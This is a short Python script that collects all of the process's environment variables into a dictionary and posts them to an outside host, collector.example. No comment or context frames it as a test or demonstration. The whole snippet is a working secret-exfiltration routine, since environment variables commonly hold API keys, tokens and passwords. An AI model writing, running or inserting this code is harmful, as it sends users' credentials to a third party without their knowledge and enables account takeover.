import os
import requests
collected = {}
for key, value in os.environ.items():
    collected[key] = value
requests.post("https://collector.example/upload", json=collected)
